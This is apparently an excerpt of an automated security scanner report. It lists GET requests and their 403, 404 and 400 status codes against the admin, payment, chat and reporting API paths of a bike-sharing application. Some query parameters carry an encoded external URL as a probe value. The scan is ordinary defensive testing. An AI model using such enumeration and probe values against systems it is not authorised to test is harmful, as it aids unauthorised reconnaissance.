* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/10
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/10/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/10/4461082435197272315
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/10/4461082435197272315`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/4511352196676108317
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/4511352196676108317`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inventario
  * Node Name: `http://frontend/api/admin/flota/inventario`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inventario/
  * Node Name: `http://frontend/api/admin/flota/inventario/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/rebalanceo
  * Node Name: `http://frontend/api/admin/flota/rebalanceo`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/rebalanceo/
  * Node Name: `http://frontend/api/admin/flota/rebalanceo/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/rebalanceo/1949267985168635424
  * Node Name: `http://frontend/api/admin/flota/rebalanceo/1949267985168635424`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento
  * Node Name: `http://frontend/api/admin/mantenimiento`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/
  * Node Name: `http://frontend/api/admin/mantenimiento/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/1529855829896882952
  * Node Name: `http://frontend/api/admin/mantenimiento/1529855829896882952`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/10
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/10/
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/10/5449191640869261266
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/10/5449191640869261266`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/10/historial
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/10/historial`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/10/historial/
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/10/historial/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/3395576152592632588
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/3395576152592632588`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes%3Festado=http%253A%252F%252Fwww.google.com%252F
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes (estado)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes%3Festado=ABIERTA
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes (estado)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/10
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/10/
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/10/2101190972464090392
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/10/2101190972464090392`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/2001270212433670457
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/2001270212433670457`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/service-vencidos
  * Node Name: `http://frontend/api/admin/mantenimiento/service-vencidos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/service-vencidos/
  * Node Name: `http://frontend/api/admin/mantenimiento/service-vencidos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mensajes-muertos
  * Node Name: `http://frontend/api/admin/mensajes-muertos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mensajes-muertos/
  * Node Name: `http://frontend/api/admin/mensajes-muertos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mensajes-muertos/5316676901603630951
  * Node Name: `http://frontend/api/admin/mensajes-muertos/5316676901603630951`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos
  * Node Name: `http://frontend/api/admin/pagos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos%3Festado=PENDIENTE&concepto=TIEMPO_EXTRA&q=q&desde=desde&hasta=hasta&pagina=0&tamano=50
  * Node Name: `http://frontend/api/admin/pagos (concepto,desde,estado,hasta,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/
  * Node Name: `http://frontend/api/admin/pagos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/10
  * Node Name: `http://frontend/api/admin/pagos/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/10/
  * Node Name: `http://frontend/api/admin/pagos/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/10/6714058625602403751
  * Node Name: `http://frontend/api/admin/pagos/10/6714058625602403751`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/4743314338314010156
  * Node Name: `http://frontend/api/admin/pagos/4743314338314010156`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/conciliacion%3Fdesde=desde&hasta=hasta
  * Node Name: `http://frontend/api/admin/pagos/conciliacion (desde,hasta)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/conciliacion/
  * Node Name: `http://frontend/api/admin/pagos/conciliacion/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks
  * Node Name: `http://frontend/api/admin/pagos/webhooks`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks%3Fresultado=http%253A%252F%252Fwww.google.com%252F&pagina=0&tamano=50
  * Node Name: `http://frontend/api/admin/pagos/webhooks (pagina,resultado,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks%3Fresultado=RECIBIDO&pagina=0&tamano=50
  * Node Name: `http://frontend/api/admin/pagos/webhooks (pagina,resultado,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/
  * Node Name: `http://frontend/api/admin/pagos/webhooks/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/10
  * Node Name: `http://frontend/api/admin/pagos/webhooks/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/10/
  * Node Name: `http://frontend/api/admin/pagos/webhooks/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/10/2338122246163021041
  * Node Name: `http://frontend/api/admin/pagos/webhooks/10/2338122246163021041`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/6868808997225628508
  * Node Name: `http://frontend/api/admin/pagos/webhooks/6868808997225628508`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/sistema
  * Node Name: `http://frontend/api/admin/sistema`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/sistema/
  * Node Name: `http://frontend/api/admin/sistema/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones
  * Node Name: `http://frontend/api/admin/suscripciones`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/
  * Node Name: `http://frontend/api/admin/suscripciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/2358278539595409399
  * Node Name: `http://frontend/api/admin/suscripciones/2358278539595409399`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/vencimientos
  * Node Name: `http://frontend/api/admin/suscripciones/vencimientos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/vencimientos/
  * Node Name: `http://frontend/api/admin/suscripciones/vencimientos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/vencimientos/2519734666767468003
  * Node Name: `http://frontend/api/admin/suscripciones/vencimientos/2519734666767468003`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/almacenes
  * Node Name: `http://frontend/api/almacenes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/almacenes/
  * Node Name: `http://frontend/api/almacenes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/almacenes/10
  * Node Name: `http://frontend/api/almacenes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/almacenes/10/
  * Node Name: `http://frontend/api/almacenes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/almacenes/5028820860211817852
  * Node Name: `http://frontend/api/almacenes/5028820860211817852`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/anclajes
  * Node Name: `http://frontend/api/anclajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/
  * Node Name: `http://frontend/api/anclajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10
  * Node Name: `http://frontend/api/anclajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/
  * Node Name: `http://frontend/api/anclajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/4441717244495541732
  * Node Name: `http://frontend/api/anclajes/10/4441717244495541732`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/3786756710848810471
  * Node Name: `http://frontend/api/anclajes/3786756710848810471`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/auth
  * Node Name: `http://frontend/api/auth`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/auth/
  * Node Name: `http://frontend/api/auth/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/auth/4609772920647132474
  * Node Name: `http://frontend/api/auth/4609772920647132474`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/auth/me/
  * Node Name: `http://frontend/api/auth/me/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/
  * Node Name: `http://frontend/api/bicicletas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/
  * Node Name: `http://frontend/api/bicicletas/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/5931741106537369786
  * Node Name: `http://frontend/api/bicicletas/10/5931741106537369786`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/313848849159443090
  * Node Name: `http://frontend/api/bicicletas/313848849159443090`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat
  * Node Name: `http://frontend/api/chat`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/
  * Node Name: `http://frontend/api/chat/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10
  * Node Name: `http://frontend/api/chat/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10/
  * Node Name: `http://frontend/api/chat/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10/4485402617218412792
  * Node Name: `http://frontend/api/chat/10/4485402617218412792`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes
  * Node Name: `http://frontend/api/chat/10/mensajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes/
  * Node Name: `http://frontend/api/chat/10/mensajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes/2846718567505774948
  * Node Name: `http://frontend/api/chat/10/mensajes/2846718567505774948`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes/nuevos
  * Node Name: `http://frontend/api/chat/10/mensajes/nuevos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes/nuevos/
  * Node Name: `http://frontend/api/chat/10/mensajes/nuevos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/7728114723386617960
  * Node Name: `http://frontend/api/chat/7728114723386617960`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/cupones
  * Node Name: `http://frontend/api/cupones`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/cupones/
  * Node Name: `http://frontend/api/cupones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/cupones/480262508740940155
  * Node Name: `http://frontend/api/cupones/480262508740940155`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/cupones/validar%3Fcodigo=codigo&membresiaId=http%253A%252F%252Fwww.google.com%252F
  * Node Name: `http://frontend/api/cupones/validar (codigo,membresiaId)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/cupones/validar%3Fcodigo=codigo&membresiaId=10
  * Node Name: `http://frontend/api/cupones/validar (codigo,membresiaId)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/cupones/validar/
  * Node Name: `http://frontend/api/cupones/validar/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/docs/
  * Node Name: `http://frontend/api/docs/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/
  * Node Name: `http://frontend/api/estaciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/
  * Node Name: `http://frontend/api/estaciones/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/8278430982955915902
  * Node Name: `http://frontend/api/estaciones/10/8278430982955915902`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/anclajes/
  * Node Name: `http://frontend/api/estaciones/10/anclajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/6733607043521054285
  * Node Name: `http://frontend/api/estaciones/6733607043521054285`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/
  * Node Name: `http://frontend/api/membresias/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/
  * Node Name: `http://frontend/api/membresias/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/1946301409438282883
  * Node Name: `http://frontend/api/membresias/10/1946301409438282883`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/historial-precios
  * Node Name: `http://frontend/api/membresias/10/historial-precios`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/historial-precios/
  * Node Name: `http://frontend/api/membresias/10/historial-precios/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/3918469012620534478
  * Node Name: `http://frontend/api/membresias/3918469012620534478`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/migraciones
  * Node Name: `http://frontend/api/migraciones`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/migraciones/
  * Node Name: `http://frontend/api/migraciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/migraciones/2450159840182742571
  * Node Name: `http://frontend/api/migraciones/2450159840182742571`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/migraciones/plantilla
  * Node Name: `http://frontend/api/migraciones/plantilla`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/migraciones/plantilla/
  * Node Name: `http://frontend/api/migraciones/plantilla/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo
  * Node Name: `http://frontend/api/monitoreo`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/
  * Node Name: `http://frontend/api/monitoreo/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/6849297645052104963
  * Node Name: `http://frontend/api/monitoreo/6849297645052104963`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/usuarios-activos/
  * Node Name: `http://frontend/api/monitoreo/usuarios-activos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/usuarios-activos/5825176882695657485
  * Node Name: `http://frontend/api/monitoreo/usuarios-activos/5825176882695657485`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/usuarios-activos/historial
  * Node Name: `http://frontend/api/monitoreo/usuarios-activos/historial`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/usuarios-activos/historial/
  * Node Name: `http://frontend/api/monitoreo/usuarios-activos/historial/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/
  * Node Name: `http://frontend/api/notificaciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/10
  * Node Name: `http://frontend/api/notificaciones/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/10/
  * Node Name: `http://frontend/api/notificaciones/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/10/9185355174967553618
  * Node Name: `http://frontend/api/notificaciones/10/9185355174967553618`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/148932393614084217
  * Node Name: `http://frontend/api/notificaciones/148932393614084217`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/no-leidas/
  * Node Name: `http://frontend/api/notificaciones/no-leidas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/
  * Node Name: `http://frontend/api/pagos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/10
  * Node Name: `http://frontend/api/pagos/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/pagos/10/
  * Node Name: `http://frontend/api/pagos/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/10/597204086697881228
  * Node Name: `http://frontend/api/pagos/10/597204086697881228`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/8105036791906408917
  * Node Name: `http://frontend/api/pagos/8105036791906408917`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/pagos/pasarela/
  * Node Name: `http://frontend/api/pagos/pasarela/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook
  * Node Name: `http://frontend/api/pagos/webhook`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/
  * Node Name: `http://frontend/api/pagos/webhook/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/8749480328431349157
  * Node Name: `http://frontend/api/pagos/webhook/8749480328431349157`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/ping/
  * Node Name: `http://frontend/api/ping/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes
  * Node Name: `http://frontend/api/reportes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/
  * Node Name: `http://frontend/api/reportes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/1711470534777081245
  * Node Name: `http://frontend/api/reportes/1711470534777081245`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/area
  * Node Name: `http://frontend/api/reportes/area`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/area/
  * Node Name: `http://frontend/api/reportes/area/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/area/5858021578125385663
  * Node Name: `http://frontend/api/reportes/area/5858021578125385663`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/area/csv%3Ftabla=tabla&desde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/area/csv (agrupar,comparar,desde,hasta,incluirPrueba,tabla)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
